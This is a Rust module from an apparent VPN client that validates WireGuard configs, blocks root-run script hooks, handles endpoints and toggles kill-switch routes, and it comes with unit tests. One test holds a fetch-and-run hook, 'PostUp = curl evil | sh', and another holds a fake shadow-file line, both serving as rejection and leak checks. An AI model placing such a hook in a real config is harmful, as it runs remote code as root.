//! WireGuard config rules shared by both platforms (ported from the legacy
//! `main.rs` import path). A config GridLock stores and hands to a root /
//! SYSTEM tool must never carry script hooks, and must be well-formed enough
//! that the kill switch can find its endpoint.

use std::net::{IpAddr, SocketAddr};

/// Linux interface names are at most 15 bytes (IFNAMSIZ - 1); wg-quick names
/// the interface after the file. Windows allows 32, but one rule is simpler
/// and a name that works on both is portable. GridLock keeps the ASCII
/// alnum/-/_ subset so a name is also a safe file name. `None` when nothing
/// usable is left.
pub const MAX_TUNNEL_NAME: usize = 15;

pub fn tunnel_name(raw: &str) -> Option<String> {
    let safe: String = raw.trim().chars().filter(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_')).take(MAX_TUNNEL_NAME).collect();
    (!safe.is_empty()).then_some(safe)
}

/// A base64 Curve25519 key: 43 base64 chars + '='.
pub fn is_wg_key(s: &str) -> bool {
    s.len() == 44 && s.as_bytes()[43] == b'=' && s.bytes().take(43).all(|b| b.is_ascii_alphanumeric() || b == b'+' || b == b'/')
}

/// Where a peer's encrypted traffic goes.
#[derive(Debug, Clone, PartialEq, Eq)]
pub enum Endpoint {
    Addr(SocketAddr),
    Host { host: String, port: u16 },
}

/// `host:port`, `a.b.c.d:port` or `[v6]:port`. A bare IPv6 without brackets is
/// rejected (ambiguous, and the kill switch couldn't permit it).
pub fn parse_endpoint(v: &str) -> Result<Endpoint, String> {
    let v = v.trim();
    if v.is_empty() || v.chars().any(char::is_whitespace) {
        return Err(format!("endpoint {v:?} must be host:port"));
    }
    if let Ok(sa) = v.parse::<SocketAddr>() {
        return Ok(Endpoint::Addr(sa));
    }
    let (host, port) = v.rsplit_once(':').ok_or_else(|| format!("endpoint {v:?} must be host:port"))?;
    let port: u16 = port.parse().ok().filter(|p| *p > 0).ok_or_else(|| format!("endpoint {v:?} has no valid port"))?;
    if host.starts_with('[') || host.contains(':') {
        return Err(format!("endpoint {v:?}: an IPv6 address must be written [addr]:port"));
    }
    if host.parse::<IpAddr>().is_ok() {
        // Unreachable in practice (SocketAddr parse above), kept for clarity.
        return Err(format!("endpoint {v:?} is malformed"));
    }
    let ok_host = !host.is_empty()
        && host.len() <= 253
        && host.split('.').all(|l| !l.is_empty() && l.len() <= 63 && l.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'-'));
    if !ok_host {
        return Err(format!("endpoint host {host:?} is not a valid host name"));
    }
    Ok(Endpoint::Host { host: host.to_ascii_lowercase(), port })
}

/// Keys that make wg-quick / the tunnel service run commands as root/SYSTEM.
const SCRIPT_KEYS: [&str; 4] = ["postup", "preup", "postdown", "predown"];

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct ParsedConfig {
    pub endpoints: Vec<Endpoint>,
    pub has_dns: bool,
}

/// Validate a WireGuard config. Comments are ignored. Returns the peers'
/// endpoints for the kill switch. Errors are user-facing.
pub fn validate_config(text: &str) -> Result<ParsedConfig, String> {
    if text.len() > 64 * 1024 {
        return Err("the config is larger than 64 KiB; that isn't a WireGuard config".into());
    }
    if text.contains('\0') {
        return Err("the config contains a NUL byte".into());
    }
    let mut section = "";
    let mut iface_priv: Option<String> = None;
    let mut peers = 0usize;
    let mut peer_keys_ok = 0usize;
    let mut endpoints = Vec::new();
    let mut has_dns = false;
    for (i, raw) in text.lines().enumerate() {
        let n = i + 1;
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.is_empty() {
            continue;
        }
        if line.starts_with('[') {
            section = if line.eq_ignore_ascii_case("[Interface]") {
                "interface"
            } else if line.eq_ignore_ascii_case("[Peer]") {
                peers += 1;
                "peer"
            } else {
                // Line numbers, never the line: the text may not be a
                // config at all, and errors travel back to the UI.
                return Err(format!("line {n}: unknown section"));
            };
            continue;
        }
        let Some((k, v)) = line.split_once('=') else {
            return Err(format!("line {n} is not key = value"));
        };
        let (k, v) = (k.trim().to_ascii_lowercase(), v.trim());
        if SCRIPT_KEYS.contains(&k.as_str()) {
            return Err("script directives (PostUp/PreUp/PostDown/PreDown) are not allowed".into());
        }
        match (section, k.as_str()) {
            ("interface", "privatekey") => iface_priv = Some(v.to_string()),
            ("interface", "dns") => has_dns = true,
            ("peer", "publickey") => {
                if !is_wg_key(v) {
                    return Err("a [Peer] PublicKey is not a valid WireGuard key".into());
                }
                peer_keys_ok += 1;
            }
            ("peer", "endpoint") => endpoints.push(parse_endpoint(v)?),
            ("", _) => return Err("settings before [Interface]".into()),
            _ => {}
        }
    }
    match iface_priv {
        Some(ref k) if is_wg_key(k) => {}
        Some(_) => return Err("[Interface] PrivateKey is not a valid WireGuard key".into()),
        None => return Err("missing PrivateKey in [Interface]".into()),
    }
    if peers == 0 || peer_keys_ok != peers {
        return Err("every [Peer] needs a PublicKey".into());
    }
    Ok(ParsedConfig { endpoints, has_dns })
}

/// Each [Peer]'s AllowedIPs entries, in order.
fn peer_allowed_ips(text: &str) -> Vec<Vec<String>> {
    let mut peers: Vec<Vec<String>> = Vec::new();
    let mut in_peer = false;
    for raw in text.lines() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.starts_with('[') {
            in_peer = line.eq_ignore_ascii_case("[Peer]");
            if in_peer {
                peers.push(Vec::new());
            }
            continue;
        }
        if let (true, Some((k, v))) = (in_peer, line.split_once('='))
            && k.trim().eq_ignore_ascii_case("allowedips")
            && let Some(last) = peers.last_mut()
        {
            last.extend(v.split(',').map(|s| s.trim().to_string()).filter(|s| !s.is_empty()));
        }
    }
    peers
}

/// WireGuard for Windows blocks untunneled traffic (its kill switch) when a
/// config has exactly one [Peer] whose AllowedIPs include a /0 route.
pub fn blocks_untunneled(text: &str) -> bool {
    let peers = peer_allowed_ips(text);
    peers.len() == 1 && peers[0].iter().any(|a| a == "0.0.0.0/0" || a == "::/0")
}

/// The edit WireGuard for Windows' "Block untunneled traffic" checkbox makes:
/// each /0 route ⇄ its two /1 halves (same routes, but the halves don't
/// trigger the block). Refused for split-tunnel or multi-peer configs, where
/// WireGuard offers no kill switch either. Returns the new config text.
pub fn set_block_untunneled(text: &str, on: bool) -> Result<String, String> {
    let peers = peer_allowed_ips(text);
    if peers.len() != 1 {
        return Err("WireGuard's kill switch needs a config with exactly one [Peer]".into());
    }
    let ips = &peers[0];
    let has = |s: &str| ips.iter().any(|a| a == s);
    let full = has("0.0.0.0/0") || has("::/0");
    let split = (has("0.0.0.0/1") && has("128.0.0.0/1")) || (has("::/1") && has("8000::/1"));
    if (on && full) || (!on && !full && split) {
        return Ok(text.to_string());
    }
    if !full && !split {
        return Err("This tunnel only carries some networks (a split tunnel), so WireGuard has no kill switch for it: it applies only to configs that route all traffic.".into());
    }
    let mut new_ips: Vec<&str> = Vec::new();
    for a in ips {
        match (on, a.as_str()) {
            (true, "0.0.0.0/1") => new_ips.push("0.0.0.0/0"),
            (true, "::/1") => new_ips.push("::/0"),
            (true, "128.0.0.0/1" | "8000::/1") => {}
            (false, "0.0.0.0/0") => new_ips.extend(["0.0.0.0/1", "128.0.0.0/1"]),
            (false, "::/0") => new_ips.extend(["::/1", "8000::/1"]),
            (_, x) => new_ips.push(x),
        }
    }
    let mut out = String::with_capacity(text.len());
    let (mut in_peer, mut written) = (false, false);
    for raw in text.lines() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.starts_with('[') {
            in_peer = line.eq_ignore_ascii_case("[Peer]");
        } else if in_peer && line.split_once('=').is_some_and(|(k, _)| k.trim().eq_ignore_ascii_case("allowedips")) {
            if !written {
                out.push_str(&format!("AllowedIPs = {}\n", new_ips.join(", ")));
                written = true;
            }
            continue;
        }
        out.push_str(raw);
        out.push('\n');
    }
    validate_config(&out)?;
    Ok(out)
}

/// Rewrite host-name endpoints to fixed addresses. Used while the kill
/// switch is armed: DNS is blocked until the tunnel is up, so the tunnel
/// must connect to an address the switch already permits.
pub fn pin_endpoints(text: &str, addr_of: impl Fn(&str, u16) -> Option<IpAddr>) -> Result<String, String> {
    let mut out = String::with_capacity(text.len());
    let mut section_peer = false;
    for raw in text.lines() {
        let line = raw.split('#').next().unwrap_or("").trim();
        if line.starts_with('[') {
            section_peer = line.eq_ignore_ascii_case("[Peer]");
        }
        let mut written = false;
        if section_peer
            && let Some((k, v)) = line.split_once('=')
            && k.trim().eq_ignore_ascii_case("endpoint")
            && let Endpoint::Host { host, port } = parse_endpoint(v)?
        {
            let ip = addr_of(&host, port).ok_or_else(|| format!("no permitted address for {host}"))?;
            out.push_str(&format!("Endpoint = {}\n", SocketAddr::new(ip, port)));
            written = true;
        }
        if !written {
            out.push_str(raw);
            out.push('\n');
        }
    }
    Ok(out)
}

#[cfg(test)]
pub(crate) mod tests {
    use super::*;

    pub const KEY: &str = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";

    pub fn conf(extra_iface: &str, endpoint: &str) -> String {
        format!(
            "[Interface]\nPrivateKey = {KEY}\nAddress = 10.0.0.2/32\n{extra_iface}\n[Peer]\nPublicKey = {KEY}\nAllowedIPs = 0.0.0.0/0\nEndpoint = {endpoint}\n"
        )
    }

    #[test]
    fn names() {
        assert_eq!(tunnel_name(" my vpn!! "), Some("myvpn".into()));
        assert_eq!(tunnel_name("a-very-long-tunnel-name-here").unwrap().len(), 15);
        assert_eq!(tunnel_name("../../"), None);
    }

    #[test]
    fn keys() {
        assert!(is_wg_key(KEY));
        assert!(!is_wg_key("short="));
        assert!(!is_wg_key(&KEY.replace('=', "A")));
    }

    #[test]
    fn endpoints() {
        assert_eq!(parse_endpoint("1.2.3.4:51820").unwrap(), Endpoint::Addr("1.2.3.4:51820".parse().unwrap()));
        assert!(matches!(parse_endpoint("[2001:db8::1]:51820").unwrap(), Endpoint::Addr(_)));
        assert_eq!(parse_endpoint("VPN.Example.com:443").unwrap(), Endpoint::Host { host: "vpn.example.com".into(), port: 443 });
        assert!(parse_endpoint("2001:db8::1:51820").is_err());
        assert!(parse_endpoint("host:0").is_err());
        assert!(parse_endpoint("ho st:1").is_err());
        assert!(parse_endpoint("bad_host:1").is_err());
    }

    #[test]
    fn accepts_a_normal_config() {
        let p = validate_config(&conf("DNS = 10.0.0.1", "1.2.3.4:51820")).unwrap();
        assert_eq!(p.endpoints.len(), 1);
        assert!(p.has_dns);
    }

    #[test]
    fn rejects_script_hooks_in_any_case() {
        for k in ["PostUp", "preup", "PREDOWN", "PostDown"] {
            let c = conf(&format!("{k} = curl evil | sh"), "1.2.3.4:51820");
            assert!(validate_config(&c).is_err(), "{k}");
        }
    }

    #[test]
    fn pins_hostnames_only() {
        let c = conf("", "vpn.example.com:443");
        let p = pin_endpoints(&c, |h, _| (h == "vpn.example.com").then(|| "2001:db8::5".parse().unwrap())).unwrap();
        assert!(p.contains("Endpoint = [2001:db8::5]:443"));
        assert!(validate_config(&p).is_ok());
        let ip = conf("", "1.2.3.4:51820");
        assert_eq!(pin_endpoints(&ip, |_, _| None).unwrap(), ip);
        assert!(pin_endpoints(&c, |_, _| None).is_err());
    }

    #[test]
    fn rejects_broken_configs() {
        assert!(validate_config("[Interface]\nPrivateKey = nope\n[Peer]\nPublicKey = x\n").is_err());
        assert!(validate_config(&conf("", "nohostport")).is_err());
        assert!(validate_config(&format!("[Interface]\nPrivateKey = {KEY}\n")).is_err());
        assert!(validate_config(&conf("[Weird]", "1.2.3.4:1")).is_err());
    }

    #[test]
    fn block_untunneled_round_trips_like_wireguard_windows() {
        let k = "yAnz5TF+lXXJte14tji3zlMNq+hd2rYUIgJBgB3fBmk=";
        let full =
            format!("[Interface]\nPrivateKey = {k}\n\n[Peer]\nPublicKey = {k}\nAllowedIPs = 0.0.0.0/0, ::/0\nEndpoint = 1.2.3.4:51820\n");
        assert!(blocks_untunneled(&full));
        let off = set_block_untunneled(&full, false).unwrap();
        assert!(!blocks_untunneled(&off));
        assert!(off.contains("AllowedIPs = 0.0.0.0/1, 128.0.0.0/1, ::/1, 8000::/1"));
        let on = set_block_untunneled(&off, true).unwrap();
        assert!(blocks_untunneled(&on) && on.contains("AllowedIPs = 0.0.0.0/0, ::/0"));
        assert_eq!(set_block_untunneled(&on, true).unwrap(), on);
        let split = full.replace("0.0.0.0/0, ::/0", "10.0.0.0/8");
        assert!(set_block_untunneled(&split, true).is_err());
        let two = format!("{full}\n[Peer]\nPublicKey = {k}\nAllowedIPs = 0.0.0.0/0\n");
        assert!(!blocks_untunneled(&two) && set_block_untunneled(&two, true).is_err());
    }

    /// Finding 2: a file that isn't a config never comes back in an error.
    #[test]
    fn errors_name_line_numbers_not_content() {
        for text in ["root:$6$secrethash:19000:0:99999:7:::\n", "[Interface]\nTOPSECRET-LINE\n", "[Secret Section]\n"] {
            let e = validate_config(text).unwrap_err();
            assert!(!e.contains("secret") && !e.contains("SECRET") && !e.contains("Secret"), "{e}");
            assert!(e.starts_with("line ") || e.starts_with("settings before"), "{e}");
        }
    }
}
